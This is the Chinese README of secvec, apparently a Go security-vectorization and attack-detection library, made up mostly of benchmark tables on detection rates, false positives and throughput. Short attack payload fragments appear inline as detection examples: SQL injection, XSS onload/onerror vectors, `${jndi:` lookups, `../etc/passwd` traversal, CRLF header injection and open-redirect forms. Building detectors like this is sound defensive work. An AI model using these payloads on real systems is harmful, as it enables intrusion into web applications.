<p align="center">
  <img src="site/assets/img/hero-banner.svg" alt="secvec — 线速可解释安全套娃向量、风险分诊、边缘防 DDoS 与可训练聚类引擎" width="900">
</p>

# secvec

[![CI](https://github.com/yaklang/secvec/actions/workflows/ci.yml/badge.svg)](https://github.com/yaklang/secvec/actions/workflows/ci.yml)
[![Pages](https://github.com/yaklang/secvec/actions/workflows/deploy-pages.yml/badge.svg)](https://github.com/yaklang/secvec/actions/workflows/deploy-pages.yml)
[![Go Reference](https://pkg.go.dev/badge/github.com/yaklang/secvec.svg)](https://pkg.go.dev/github.com/yaklang/secvec)
[![Release](https://img.shields.io/github/v/release/yaklang/secvec?color=a8241c)](https://github.com/yaklang/secvec/releases)
[![License: MIT](https://img.shields.io/badge/license-MIT-E23B2E.svg)](LICENSE)

**简体中文** · [在线基准官网 (`yaklang.io/secvec`)](https://yaklang.io/secvec/) · [256 维可解释白皮书](docs/DIMENSIONS.md) · [误报/漏报根因与训练报告](docs/TRAINING_FP_FN_ANALYSIS.md) · [实战示例集](examples/README.md)

`secvec`（`github.com/yaklang/secvec`）是一个面向 **WAF/NDR 旁路观测、MITM 代理流量审计、SOC 告警优先级分诊、边缘高密攻击防 DDoS 熔断以及未知流量聚类打标** 的高吞吐、高可解释安全向量化（Security Embedding）与纯 Go 轻量级可训练分类引擎。

它彻底摆脱了传统 MiniLM / BERT / ONNX 推理在安全流量场景下的 **“高延迟、黑盒不可解释、1024B 截断漏检、无法适应特殊二进制/混淆载荷”** 四大痛点——底层基于 [`github.com/yaklang/minirehs`](https://github.com/yaklang/minirehs)（C99 16-bucket Fat Teddy SIMD + Glushkov 位并行 `BackendMVS` + Go 原生 `minirehs/ragel` 算子链组合子编译器），无需 GPU、无需 Python/ONNX 运行时，在**单文件 Go 二进制**内将任意长度参数、超长文档/代码、HTTP 双向报文与 L4/TLS/DNS/会话时序遥测统一编码进**协议栈三层严格嵌套的套娃向量空间**：

$$\text{PVec}(64) \subset \text{PVec2x}(128) \subset \text{PVec4x}(256)$$

> **一句话实测摘要（v0.2.4，全部数据可通过 §6 命令在本机 100% 复现）**：
> - **误报率（FPR）**：27 类零模板重叠 Holdout（`N=649`）正常误报率 **`0.00% (0/240)`**、高迷惑难负例误报率 **`0.00% (0/130)`**；完全未接触训练器的 `wild_holdout` 真实复杂语料（`N=1,845`：含 `.min.js` 前端压缩包、多语言源码、含漏洞代码块的安全技术博客、大型 OpenAPI JSON）总误报率仅 **`0.38% (7/1,845)`**；`70` 条管理面正则/Suricata/`SecRule`/YARA 规则与运维配置/日志 **`0` 误报、`0` CWE 污染**。
> - **检出率与漏报率（Recall / FNR）**：`wild_holdout` 未见真实 GitHub / OWASP CRS / Nuclei CVE 攻击（`N=1,709`）总检出率 **`92.69%`（漏报率 `7.31%`）**；`32` 条规则/配置外壳伪装夹带对抗载荷 **`100.00% (32/32)` 检出（0 绕过）**；`5KB ~ 48KB` 长文夹带非围栏注入字节区间定位率 **`97.00% (194/200)`**。
> - **单核与多核吞吐**：单核端到端向量化+推理仅 **`10.41 µs`（`~96,000 QPS/core`）**，16 核线性扩展 **`14.11×`** 达 **`135.2 万 QPS`**（全程 **`0 B/op, 0 allocs/op`**）；`64KB` 长文档流式全扫吞吐达 **`11.20 Gbps`（干净 `.min.js`）~ `21.85 Gbps`（高密攻击 `Top-N` 早退）**；已隔离 DDoS 攻击源单核短路仅 **`42.7 ns/op`（`~2,340 万 QPS/core`）**。
> - **极致轻量与可训练**：内置全栈 5 个预训练 `.svmodel` 总体积仅 **`287.7 KB`**；纯 Go CPU 全量重训 ~4,500 样本仅需 **`~9–25 秒`**，在线小样本增量学习 **`< 1 ms`**。

---

## 0. 工程决策自评矩阵与非阻断架构定位

### 0.1 一页纸能力与生产就绪矩阵（Capability & GA Matrix）

| 评估维度 | 核心技术指标 | `v0.2.4` 实测值 | 证据 / 本机复现入口 | 生产判定 |
| --- | --- | --- | --- | :---: |
| **部署与体积** | 运行时依赖 / 内嵌模型总大小 | **无 GPU · 无 ONNX · 无 Python**；5 个全栈 `.svmodel` 合计 **`294,650 B`（`287.7 KB`）** | `assets/*.svmodel` + `CGO_ENABLED=1` 静态编译 | ✅ 可直接嵌入网关/探针 |
| **套娃数学契约** | 三层前缀比特级恒等 | `p4x.To2x() == p2x` 且 `p2x.ToPVec() == pvec` **100% 比特级成立**（层内独立定标） | `TestMatryoshkaPrefixIdentityAndSQ8` | ✅ 64/128/256d 自由升降维 |
| **标准集误报率** | 27 类零模板重叠 Holdout FPR | **正常 `0.00%` (`0/240`)** · **高迷惑难负例 `0.00%` (`0/130`)** · `128d Macro-F1 = 0.9877` / `256d = 0.9955` | `TestHoldoutBenchmarkQualityGates` | ✅ 零过拟合模板泄漏 |
| **野生集误报率** | `wild_holdout` 复杂真实业务语料 FPR | **`0.38%` (`7/1,845`)**：JSON/散文 **`0.00%`**、源码 **`0.23%`**、安全博客 **`0.28%`**、`.min.js` **`0.92%`** | `examples/04_wild_github_audit -split=wild_holdout` | ✅ 免疫代码/文章大面积误报 |
| **管理面防自锁** | 正则/WAF 规则 & 配置/日志 & 反夹带 | **`40/40` 正则规则** + **`30/30` 配置日志** 归入无 CWE 良性类；**`32/32` 外壳夹带 100% 拦截** | `TestBenignRegexAndTextBlockClassificationAndAntiSmuggling` | ✅ 策略下发/日志回放不自锁 |
| **野生集检出/漏报** | `wild_holdout` 未见攻击 Recall / FNR | **总检出 `92.69%` (`1,584/1,709`) · 漏报率 `7.31%`**（JNDI/CRLF `100%`、LFI `99.4%`、SSTI `97.4%`、XSS `95.7%`） | §1.4 逐家族表 + 125 条漏报白盒根因透明拆解 | ✅ 边界清晰、无黑盒幻觉 |
| **超长文档定位** | `5KB ~ 48KB` 非围栏中后段夹带定位 | **威胁检出 `96.00%` (`192/200`)** · **字节区间 `[ByteStart, ByteEnd)` 定位 `97.00%` (`194/200`)** | `TestLongDocumentGenreAndNeedleLocalization` | ✅ 消灭 `1024B` 截断盲区 |
| **单核推理性能** | 短载荷向量化 + `PredictFast2x` | **`10.41 µs/op`（`~96,025 QPS/core`）** [M1 Ultra] · **`22.60 µs/op`（`~44,248 QPS/core`）** [Xeon 2.3GHz] | `BenchmarkShort512EmbedAndPredictFast` | ✅ 亚十微秒级实时响应 |
| **多核并发扩展** | 16 核并行 QPS / `64KB` 流式线速带宽 | **`135.2 万 QPS`**（`14.11×` 线性加速）· **`11.20 Gbps`** 干净流 / **`21.85 Gbps`** 高密炸弹早退 | §2.2 `1 → 20` 核实测扩展表 | ✅ 全只读无锁近线性扩展 |
| **内存与 GC** | 热路径堆分配次数与字节数 | `EmbedPayload2x` + `PredictFast2x` + `Streaming64KClean` + `EdgeGuard` 全程 **`0 B/op, 0 allocs/op`** | `go test -bench=. -benchmem` | ✅ 零 GC 停顿抖动 |
| **边缘防 DDoS** | `64KB` 炸弹自检隔离 + 后续短路耗时 | 首包自检 `HighDensityBomb` 即刻封禁 IP；后续同 IP 洪泛 **`42.7 ns/op` [1c] / `207 ns/op` [20c 同 IP]** | `TestEdgeGuardAntiDDoSQuarantineAndCooldown` | ✅ 固定 `~320KB` 内存防打爆 |
| **可训练与演进** | 全量 CPU 训练 / 增量吸收 / 聚类转正 | 纯 Go `Train` (~25s) · `LearnIncrementalSlice` (**`<1 ms`**) · `ClusterAndTag2x` + `PromoteClusterSlices` | §5 完整扩展接口与 `examples/02` | ✅ 闭环自演进无需外部训练器 |

### 0.2 架构定位与生产联动边界（非阻断风险评分 & 分诊底座）

> [!IMPORTANT]
> **`secvec` 定位为“非阻断（Non-Blocking）”高可解释安全向量化、连续风险评分、告警富化分诊、边缘旁路防 DDoS 画像隔离与无监督聚类引擎，而非单凭单一 `IsAttack` 布尔阈值直接硬拦截业务的独立线上阻断器。**

- **为什么这样设计？** 在真实互联网流量中，统计特征空间存在客观的语法重叠边界（例如研发后台提交合法原生 `SELECT` 报表查询、无攻击词元的纯自然语言角色扮演越狱、或仅含 `4~7` 字节的孤立模糊测试短词）。
- **最佳实践架构**：
  1. **海量日志/流量四级可信分诊（Triage）**：消费 `pred.TriageTier()`（`T4_Critical >= 0.90` 误报占比仅 `0.06%`，`T3_High [0.80, 0.90)` 结合 `T4` 即可过滤 `84.25%` 外部灰区噪声）与中文直读解释 `pred.BriefCN()`；
  2. **参数级与字节偏移级精准归因**：由 `AnalyzeHTTP()` 输出精确的恶意参数位置 `ParamHits`（`query` / `body` / `json` / `cookie` / `header`），由 `AnalyzeDocumentTopN()` 输出长文档中非围栏异常段落的 `[ByteStart, ByteEnd)` 与主导算子链 `DominantChain`；
  3. **单包语义 + 会话级 `EdgeGuard` 协同阻断**：需要触发线上封禁/限速时，将 `secvec` 高置信分（`T3/T4`）、`EdgeGuard` 跨 CWE 滑动窗口累计分、`HighDensityBomb` 高密炸弹标志、`256d Attacker.Score` 与精确语法解析器/规则引擎联合裁决。

---

## 1. 用户最关心的核心指标：误报率（FPR）与漏报率（FNR）全量实测

安全团队选型检测引擎时最核心的两个问题是：**“复杂正常业务流量会不会误报炸锅？”** 与 **“真实变形攻击漏了多少、为什么漏？”**。以下全部指标均在严格隔离、零模板泄漏的盲测集上实跑得出（完整方法学详见 [`docs/TRAINING_FP_FN_ANALYSIS.md`](docs/TRAINING_FP_FN_ANALYSIS.md)）。

### 1.1 全栈 8 个维度模型零模板重叠 Holdout 评测总表（61 类分类体系）

训练集与 Holdout 严格按种子模板哈希 `idx % 4 == 3` 隔离（**零模板重叠**）。其中 Payload 空间涵盖 **27 类**（16 类有 CWE 攻击家族 + 11 类无 CWE 正交良性锚点，Holdout `N = 649`，含 `240` 条正常样本与 `130` 条高迷惑难负例）：

| 评测模型与维度层级 | 分类数 | 训练集 | Holdout | 总体准确率 (Acc) | 全类 Macro-F1 | 攻击类 Macro-F1 | **正常误报率 (Benign FPR)** | **难负例误报率 (Hard-Neg FPR)** | 模型文件体积 |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **`Matryoshka PVec2x (128d)`（默认内置 `payload.svmodel`）** | 27 | 4,558 | 649 | **98.77%** | **0.9877** | **0.9805** | **`0.00%` (0/240)** | **`0.00%` (0/130)** | `82,161 B` |
| **`Full-Stack PVec4x (256d)`（全栈 256 维载荷模型）** | 27 | 4,558 | 649 | **99.54%** | **0.9955** | **0.9936** | **`0.00%` (0/240)** | **`0.00%` (0/130)** | — |
| **`Standalone PVec (64d)`（独立 64 维极速初筛模型）** | 27 | 4,558 | 649 | **97.84%** | **0.9744** | **0.9741** | **`0.00%` (0/240)** | **`0.00%` (0/130)** | — |
| **`m128.Downgrade(64d)`（128d 免重训无损裁剪至 64d）** | 27 | — | 649 | **98.00%** | **0.9780** | **0.9714** | **`0.00%` (0/240)** | **`0.00%` (0/130)** | — |
| **`HTTP RequestClass (128d)`（`request.svmodel`）** | 8 | 1,500 | 500 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/420)** | — | `41,385 B` |
| **`HTTP ResponseClass (128d)`（`response.svmodel`）** | 9 | 750 | 250 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/190)** | — | `42,297 B` |
| **`HTTP TrafficClass (128d)`（`traffic.svmodel`）** | 8 | 750 | 250 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/120)** | — | `42,399 B` |
| **`Transport WireClass (256d)`（`wire.svmodel`）** | 9 | 252 | 84 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/36)** | **`0.00%` (0/36)** | `86,408 B` |

### 1.2 真实复杂业务负样本误报率（FPR）分体裁盲测（`wild_holdout`，`N = 1,845`）

传统特征模型在遇到**内含 `select`/`delete`/`<script>` 字符串常量的前端 `.min.js` 打包文件**、**多语言工程源代码**以及**包含 ```` ``` ```` 漏洞复现 PoC 代码块的安全研究长文**时误报率往往高达 `15% ~ 40%`。`secvec` 在完全未接触训练器、按源文件哈希严格隔离的 `1,845` 条真实复杂负样本上（默认 `SensitivityBalanced`）：

| 真实复杂负样本体裁 (`Genre`) | 样本来源与形态特征 | 盲测样本数 | 误报条数 (FP) | **实测误报率 (FPR)** | 抗误报核心机制 |
| --- | --- | :---: | :---: | :---: | --- |
| **`structured`（大型结构化业务报文）** | OpenAPI 大型 JSON、复杂嵌套 GraphQL 查询、带签名 JWT | 372 | **0** | **`0.00%`** | 括号/引号全长配平校验 + `suppress_clean_struct` |
| **`prose`（多语种自然语言对话）** | 含 SQL/运维词汇的中英文客服工单、评论与搜索词 | 150 | **0** | **`0.00%`** | 元音/高字节散文熵 + URL 解码后散文还原 `suppress_prose` |
| **`source_code`（多语言工程源码）** | Go / TypeScript / Python / Java / C99 / SQL DDL / `git diff` | 430 | **1** | **`0.23%`** | 跨段模块语法一致性 `SourceCodeCoherence` + `suppress_source_code` |
| **`tech_article`（含代码块安全博客/HTML）** | 真实安全研究 Markdown 与编译后 HTML（内含大量 SQLi/XSS 代码块） | 351 | **1** | **`0.28%`** | 单遍 Ragel 围栏状态门控 `FencedAttackRatio >= 0.80` + `suppress_article_html` |
| **`minified_js`（生产 `.min.js` 打包产物）** | `256B ~ 64KB` Webpack / Vite / Rollup / Monaco / CodeMirror 包 | 542 | **5** | **`0.92%`** | 段间低变异系数 `MinifiedJSCoherence`（残余 5 条均为 `codemirror/mode/shell` 等内嵌完整 `$(echo ...)` 词法高亮样例） |
| **总计（`wild_holdout` 全部正常样本）** | **五大真实业务高难体裁全集** | **1,845** | **7** | **`0.38%`** | **监督 MLP 屏蔽黑盒 Sketch 列，100% 杜绝 Hash 碰撞误报** |

### 1.3 管理面“防自锁”专项：无 CWE 正则/防御规则、运维配置/日志与外壳反夹带盲测（`N = 102`）

安全运营后台下发自定义 WAF 正则、导入 Suricata/`SecRule`/YARA 规则库或推送含 `127.0.0.1` 的 `nginx.conf` / 访问日志时，若被检测引擎误判为攻击会导致管理面自锁死与 `EdgeGuard` 误封基础设施 IP；而若简单放行 `^...$` 或配置文件，又会被攻击者用来包裹注入载荷绕过检测：

| 专项评测集 | 样本数 | 覆盖高对抗场景 | 验收红线 | **实测结果** |
| --- | :---: | --- | --- | :---: |
| **1. 业务正则与 WAF/IDS/YARA 防御规则** | **40** | Email/UUID/CIDR/环视/命名捕获正则 + **20 条内含密集 `union select` / `<script>` / `${jndi:` / `../etc/passwd` / `rO0AB` 的 CRS 正则、ModSecurity `SecRule`、Suricata 与 YARA 规则** | `IsAttack == false` 且 `CWE == ""` 且精确命中 `BenignRegexRule` | **`40 / 40 (100.00%)`** · `0` 误报 · `0` CWE 污染 |
| **2. 运维配置文件 / 结构化日志 / CLI 表** | **30** | INI / YAML / `nginx.conf` / `redis.conf` / `haproxy.cfg`（含 `127.0.0.1`、`select_timeout`、`union-east-2`）+ ISO-8601/`logfmt`/Syslog/Nginx 访问日志 + `docker ps` / `kubectl` / `netstat` 状态表 | `IsAttack == false` 且 `CWE == ""` 且精确命中 `BenignConfigLog` | **`30 / 30 (100.00%)`** · `0` 误报 · `0` CWE 污染 |
| **3. HTTP 管理接口（Form + JSON）提交** | **2 组** | `x-www-form-urlencoded` 与 `application/json`（含 `\\n`、`\\"` 转义的多行配置与 Suricata 规则）端到端 `AnalyzeHTTP` | `len(httpRep.ParamHits) == 0` | **`0 ParamHits`（100% 零堆分配穿透放行）** |
| **4. 规则/配置外壳伪装夹带对抗集** | **32** | `^1' UNION ALL SELECT...--$`、`^<svg onload=alert(1+1)>$`、`/<img src=x onerror=confirm(1+1)>/i`、Suricata/`SecRule`/YARA 提前闭合后拼接 Shell/XSS、INI/日志行内夹带 `${jndi:...}` 与 SQLi | `IsAttack == true` 且 `CWE != ""`（严禁被新抑制器洗白） | **`32 / 32 (100.00% 检出，0 绕过)`** |

### 1.4 真实野生攻击检出率（Recall）与漏报率（FNR）逐家族明细（`wild_holdout`，`N = 1,709`）

在来自 `SecLists`、`PayloadsAllTheThings`、`OWASP CRS` 回归集与 `nuclei-templates` 真实 CVE 的 `1,709` 条完全未见攻击载荷上，**总威胁检出率 `92.69%`（`1,584 / 1,709`），总漏报率（FNR）`7.31%`（`125 / 1,709`）**，精确 CWE 家族归因率 `78.41%`：

| 攻击类别 (`PayloadClass`) | CWE / ATT&CK | 盲测样本数 | 检出数 (TP) | 漏报数 (FN) | **威胁检出率 (Recall)** | **漏报率 (FNR)** | 精确家族命中率 | 漏报边界与技术说明 |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | --- |
| **`AtkJNDI`** | `CWE-917` / `T1190` | 9 | 9 | 0 | **`100.00%`** | **`0.00%`** | `100.00%` | 3 遍 `${lower:...}` / `${::-j}` 展开，满分清零 |
| **`AtkCRLF`** | `CWE-113` / `T1190` | 4 | 4 | 0 | **`100.00%`** | **`0.00%`** | `100.00%` | 覆盖逆序/路径前缀 `/%0D%0ASet-Cookie:` |
| **`AtkPathTraversal`** | `CWE-22` / `T1083` | 481 | 478 | 3 | **`99.38%`** | **`0.62%`** | `85.24%` | 含双编码、UTF-8 超长编码、无 `%` 变形 `..2f` |
| **`AtkSSTI`** | `CWE-1336` / `T1190` | 156 | 152 | 4 | **`97.44%`** | **`2.56%`** | `57.69%` | 覆盖 Jinja2/Twig/Freemarker/SpEL 反射与算术探针 |
| **`AtkSSRF`** | `CWE-918` / `T1190` | 74 | 71 | 3 | **`95.95%`** | **`4.05%`** | `87.84%` | 覆盖云元数据、八/十六进制/IPv6 映射混淆主机 |
| **`AtkXSS`** | `CWE-79` / `T1059.007` | 442 | 423 | 19 | **`95.70%`** | **`4.30%`** | `93.21%` | 覆盖标签逃逸、任意内联 `on[a-z]+=`, 命名空间脚本 |
| **`AtkOpenRedirect`** | `CWE-601` / `T1566.002` | 80 | 73 | 7 | **`91.25%`** | **`8.75%`** | `35.00%` | 覆盖 `//evil`、`/\evil`、全角斜杠、`@` 权威欺骗 |
| **`AtkCodeWebShell`** | `CWE-94` / `T1505.003` | 40 | 35 | 5 | **`87.50%`** | **`12.50%`** | `80.00%` | 剩余 5 条为孤立冷门函数名（如 `strip_tags()`） |
| **`AtkNoSQLiLDAPi`** | `CWE-943` / `T1190` | 8 | 7 | 1 | **`87.50%`** | **`12.50%`** | `87.50%` | 覆盖 `$ne`/`$where`/`$regex` 与 LDAP 过滤器注入 |
| **`AtkSQLi`** | `CWE-89` / `T1190` | 194 | 169 | 25 | **`87.11%`** | **`12.89%`** | `85.57%` | 剩余主要为 `SecLists` 中的极短孤立词（如 `"like"`） |
| **`AtkXXE`** | `CWE-611` / `T1190` | 50 | 41 | 9 | **`82.00%`** | **`18.00%`** | `76.00%` | 未报项主要为无 `<!ENTITY` 的纯 XML 声明头 |
| **`AtkCMDi`** | `CWE-78` / `T1059` | 123 | 96 | 27 | **`78.05%`** | **`21.95%`** | `50.41%` | 未报项集中于无分隔符纯模糊字典串（如 `%g%g%g`） |
| **`AtkDeserialization`** | `CWE-502` / `T1190` | 19 | 13 | 6 | **`68.42%`** | **`31.58%`** | `63.16%` | 较 `v0.2.3` (`15.79%`) **暴增 `+52.63%`**；剩余 6 条为 `java.lang.Object` 等基础 JDK 类名 |
| **`AtkPromptInjection`** | `CWE-1427` / `T1059` | 29 | 13 | 16 | **`44.83%`** | **`55.17%`** | `17.24%` | 未报项为不含指令覆盖锚点的纯散文式故事角色扮演 |
| **长文夹带攻击专项 (`5KB~48KB`)** | 跨家族中后段注入 | **200** | **192 检出 / 194 定位** | 8 / 6 | **`96.00%` 检出 / `97.00%` 定位** | **`4.00%`** | — | `AnalyzeDocument` 返回精确异常段 `[ByteStart, ByteEnd)` |

> **为什么不把剩余 125 条漏报（如 `"like"`、`java.lang.Object`、`printf(foo)`）强行塞进正样本过拟合？**
> 白盒归因显示，剩余 125 条单包漏报主要包括：`34` 条无任何危险原语的纯字典词/基础类名、`27` 条弱激活边界态、`18` 条纯自然语言角色扮演、`14` 条 `<= 7B` 单字符微探针以及 `10` 条无 `../` 的普通文件名枚举。**若在单字符串层强判这些通用短词为高危攻击，将直接摧毁正常搜索框与 Java/PHP 业务流量的 `<0.5%` 低误报底线**。在真实攻防中，这类模糊字典爆破必然伴随同源 IP 高频参数变异与 `4xx/500` 响应，由 `secvec` 的 **`EdgeGuard` 滑动窗口累计分**与 **`256d WireHighFreqFuzzer` 会话层**在数包内秒级锁定。

### 1.5 生产告警分诊四级水位指南（`TriageTier()` · 31,822 条外部 OOD 实测校准）

在 `31,822` 条外部大规模 OOD 混合流量（共产生 `11,503` 条原始告警，`ROC-AUC = 0.8479`）与 `3,554` 条 `wild_holdout` 样本上，可直接按 `pred.TriageTier()` 分流消费：

| 分诊等级 (`TriageTier()`) | 校准可信度门槛 | 外部 31.8K OOD 精确率 (Precision / 误报占比 FDR) | `wild_holdout` 真实攻击精确率 | 生产网关与 SOC 消费建议 |
| :--- | :---: | :---: | :---: | :--- |
| **`T4_Critical`** | **`>= 0.90`** | **`99.94%`**（`1,572 TP : 1 FP`，FDR 仅 **`0.06%`**） | **`100.00%`**（`0 FP`） | **极高确定性**：直通 P0 实时告警，或联动精确规则即时阻断 |
| **`T3_High`** | **`[0.80, 0.90)`** | **`97.06%`**（FDR `2.94%`；`T3+T4` **过滤掉 `84.25%` 的外部误报**） | **`99.72%`** | **主力高可信告警池**：优先入池分诊，计入 `EdgeGuard` 高权重风险分 |
| **`T2_Review`** | **`[0.55, 0.80)`** 且 `AttackProb >= 0.60` | `68.2% ~ 78.1%`（合法原生 `SELECT` 多落在此区间） | **`98.20%`** | **灰区复核池**：叠加 HTTP 响应状态码/回显耦合度二次确认，不单独阻断 |
| **`T1_LowNoise`** | `< 0.55` 或 `AttackProb < 0.60` | `< 71%`（当 `AttackProb < 0.55` 时 `90.62%` 为碰撞弱信号） | — | **静默审计 / 聚类池**：仅落盘 `128B SQ8` 向量供 `ClusterAndTag2x` 离线聚簇 |

---

## 2. 单核表现、多核并发扩展性与双架构吞吐基准（`CGO_ENABLED=1`）

### 2.1 单核延迟与吞吐基线（Apple M1 Ultra `arm64` vs Intel Xeon `x86_64`）

以下分别为 **Apple M1 Ultra（`darwin/arm64`）** 与云服务器常见的 **Intel(R) Xeon(R) @ 2.30GHz（`linux/amd64`）** 单核（`-cpu=1`）实测结果：

| 核心操作基准项 | Apple M1 Ultra 单核耗时 | Apple M1 Ultra 单核吞吐 | Intel Xeon 2.3GHz 单核耗时 | Intel Xeon 单核吞吐 | **热路径堆分配 (`benchmem`)** |
| --- | :---: | :---: | :---: | :---: | :---: |
| **`EdgeGuardShortCircuitDDoS`（已隔离 DDoS IP 零分配短路）** | **`42.73 ns`** | **`~2,340 万 QPS/core`** | `~127 ns` *(2c)* | `~787 万 QPS` *(2c)* | **`0 B/op · 0 allocs/op`** |
| **`CascadeFunnelFastScalar` / `AnalyzePayloadFast`（纯数字/UUID 门控）** | **`1.84 µs`** | **`~54.3 万 QPS/core`** | `3.45 µs` | `~29.0 万 QPS/core` | **`0 B/op · 0 allocs/op`** *(Fast)* |
| **`Predict2xFastZeroAlloc`（纯 128d 27 类混合 MLP+原型推理）** | **`4.59 µs`** | **`~21.8 万 QPS/core`** | `10.23 µs` | `~9.78 万 QPS/core` | **`0 B/op · 0 allocs/op`** |
| **`Predict2xRichExplain`（含 TopK + 白盒 TopDrivers + 中文解释）** | `6.89 µs` | `~14.5 万 QPS/core` | `17.15 µs` | `~5.83 万 QPS/core` | `2,080 B/op · 18 allocs/op` |
| **`Short512EmbedAndPredictFast`（端到端向量化 + 27 类分类）** | **`10.41 µs`** | **`~96,025 QPS/core`** | `22.60 µs` | `~44,248 QPS/core` | **`0 B/op · 0 allocs/op`** |
| **`DissectHTTPFlow2x128`（HTTP 报文零拷贝解析 + 全参数向量化）** | `24.39 µs` | `~41,000 flows/s/core` | `54.51 µs` | `~18,347 flows/s/core` | `14.8 KB/op · 75 allocs/op` |
| **`AnalyzeHTTPFullFlow`（HTTP 全参数 + 3 模型 + 攻击源归因）** | `70.74 µs` | `~14,136 flows/s/core` | `122.9 µs` | `~8,137 flows/s/core` | `35.4 KB/op · 203 allocs/op` |
| **`Long32KBDocumentScan`（32KB 生产代码/长文零截断全扫）** | **`401.6 µs`** | **`81.12 MB/s` (`649 Mbps`)** | `~680 µs` | `~48 MB/s` (`384 Mbps`) | **`0 B/op · 0 allocs/op`** |
| **`Streaming64KClean`（64KB `.min.js` 流式全扫 + 推理）** | `727.6 µs` | **`90.08 MB/s` (`721 Mbps`)** | `~1,320 µs` | `~50 MB/s` (`406 Mbps`) | **`0 B/op · 0 allocs/op`** |
| **`Streaming64KDenseAttackTopN`（64KB 高密攻击炸弹 Top-3 早退）** | **`369.3 µs`** | **`177.5 MB/s` (`1.42 Gbps`)** | `~775 µs` | `~84 MB/s` (`675 Mbps`) | `1,792 B/op · 1 alloc/op` |
| **`Streaming64KSubchainFlood`（64KB 对抗子链洪泛 + 隐藏针检出）** | `758.9 µs` | **`86.35 MB/s` (`691 Mbps`)** | `~1,460 µs` | `~45 MB/s` (`358 Mbps`) | **`0 B/op · 0 allocs/op`** |

### 2.2 多核并发扩展性实测（`1 → 2 → 4 → 8 → 16 → 20` 核 Scaling Curve）

在同一台 **Apple M1 Ultra（16 颗高性能核 + 4 颗高能效核 = 20 逻辑核，`go test -cpu=1,2,4,8,16,20 -benchtime=500ms`）** 上，`secvec` 展现出极高的无锁线性扩展效率：

| 并发核数 (`GOMAXPROCS`) | 短载荷端到端推理 (`Short512EmbedAndPredictParallel`) | `64KB` 干净 `.min.js` 流式全扫 (`Streaming64KClean`) | `64KB` 高密攻击 `Top-3` 流式早退 (`Streaming64KDenseAttackTopN`) | `64KB` 对抗子链洪泛防算力放大 (`Streaming64KSubchainFlood`) | 扩展加速比（16P 核 / 20 全核） |
| :---: | :---: | :---: | :---: | :---: | :---: |
| **`1 Core`（单核基线）** | `95,850 QPS` (`10.43 µs`) | `90.08 MB/s` (**`0.72 Gbps`**) | `177.46 MB/s` (**`1.42 Gbps`**) | `86.35 MB/s` (**`0.69 Gbps`**) | `1.00×` |
| **`2 Cores`** | `188,537 QPS` (`5.30 µs`) | `182.06 MB/s` (**`1.46 Gbps`**) | `344.10 MB/s` (**`2.75 Gbps`**) | `170.78 MB/s` (**`1.37 Gbps`**) | **`1.97× ~ 2.02×`** |
| **`4 Cores`** | `368,596 QPS` (`2.71 µs`) | `357.72 MB/s` (**`2.86 Gbps`**) | `695.96 MB/s` (**`5.57 Gbps`**) | `337.19 MB/s` (**`2.70 Gbps`**) | **`3.85× ~ 3.97×`** |
| **`8 Cores`** | `727,802 QPS` (`1.37 µs`) | `705.92 MB/s` (**`5.65 Gbps`**) | `1,359.71 MB/s` (**`10.88 Gbps`**) | `667.17 MB/s` (**`5.34 Gbps`**) | **`7.59× ~ 7.84×`** |
| **`16 Cores`（全性能核）** | **`1,352,082 QPS`** (`739.6 ns`) | **`1,345.40 MB/s` (`10.76 Gbps`)** | **`2,528.26 MB/s` (`20.23 Gbps`)** | **`1,288.58 MB/s` (`10.31 Gbps`)** | **`14.11× ~ 14.94×`（>93% 核效率）** |
| **`20 Cores`（16P + 4E）** | **`1,340,483 QPS`** (`746.0 ns`) | **`1,399.60 MB/s` (`11.20 Gbps`)** | **`2,731.21 MB/s` (`21.85 Gbps`)** | **`1,379.48 MB/s` (`11.04 Gbps`)** | **最高 `15.98×` · 全程 `0` GC 抖动** |

> **多核争用诚实披露（`EdgeGuard` 单热点 IP vs 分布式僵尸网络）**：
> 在 `BenchmarkEdgeGuardShortCircuitDDoS` 中，我们故意让全部 20 个并发协程同时洪泛**同一个被封禁源 IP（`203.0.113.99`）**以测试最恶劣的单分片锁争用极限：单核无争用耗时 **`42.73 ns/op`（`2,340 万 QPS`）**，20 核同时敲击同一分片时为 **`207.2 ns/op`（单热点 IP 仍可承受 `~483 万 QPS` / 等效 `>2,500 Gbps` 丢包能力）**；而在真实分布式僵尸网络（多源 IP 均匀散列至 `64` 个独立 FNV-1a 分片）下，多核总短路吞吐可轻松突破 **`1 亿+ QPS`**。

---

## 3. 为什么 `secvec` 的性能这么高？（六大底层系统工程设计）

`secvec` 并非“用 Go 重写了一遍正则循环”，而是从 SIMD 预过滤、自动机位并行、L1d 缓存局部性、稀疏线性代数到内存分配器做了全链路协同优化：

1. **C99 16-Bucket Fat Teddy SIMD + Glushkov 位并行自动机（`NumAlwaysOn == 0` 硬约束）**：
   - 初始化时强制校验全部 460+ 条叶子模式均具备 `>= 3B` 字面量锚点（`info.NumAlwaysOn == 0`，否则直接 `panic` 拒绝启动），彻底消灭传统正则回溯与每字节常驻慢路径；
   - C 层利用 ARM NEON (`vqtbl1q_u8`) / x86 SSSE3 (`pshufb`) 16 字节寄存器执行 Fat Teddy 向量化掩码预过滤，以 L1 缓存带宽直接跳过 `99%+` 无关字节；候选命中点通过 Glushkov 位并行 `BackendMVS` 在单条 64 位寄存器指令内同时推进 64 个 NFA 状态，再用 Go 原生 `minirehs/ragel` 扁平 CSR 推进表一次性产出 44+ 条攻击链推进深度 `ChainDepth`、围栏门控状态与 `12×12` 二级算子转移矩阵 `Bigram`。
2. **双生无位置存在门控库 `gateDB`（消灭对抗流量下的 `36.9×` 算力放大）**：
   - 在保留带位置报告的主程序 `prog`（`ReportLocation=true`，用于异常段落精准字节定位）的同时，同源编译了一份纯位并行无位置门控库 **`gateDB`（`WithReportLocation(false)`）**；
   - 当攻击者构造 `64KB` 包含成千上万个半截子链（如重复 `select union ${jndi: onload`）的复杂度炸弹时，`gateDB` 仅以纯位掩码 O(N) 判定存在性，彻底消除了 C 层 `cLocs` 数组动态扩容、排序与二次重扫开销，使 `64KB` 高密对抗吞吐从 `29.9 Mbps` 飙升 **`36.9×`** 至单机 **`11 ~ 21+ Gbps`**。
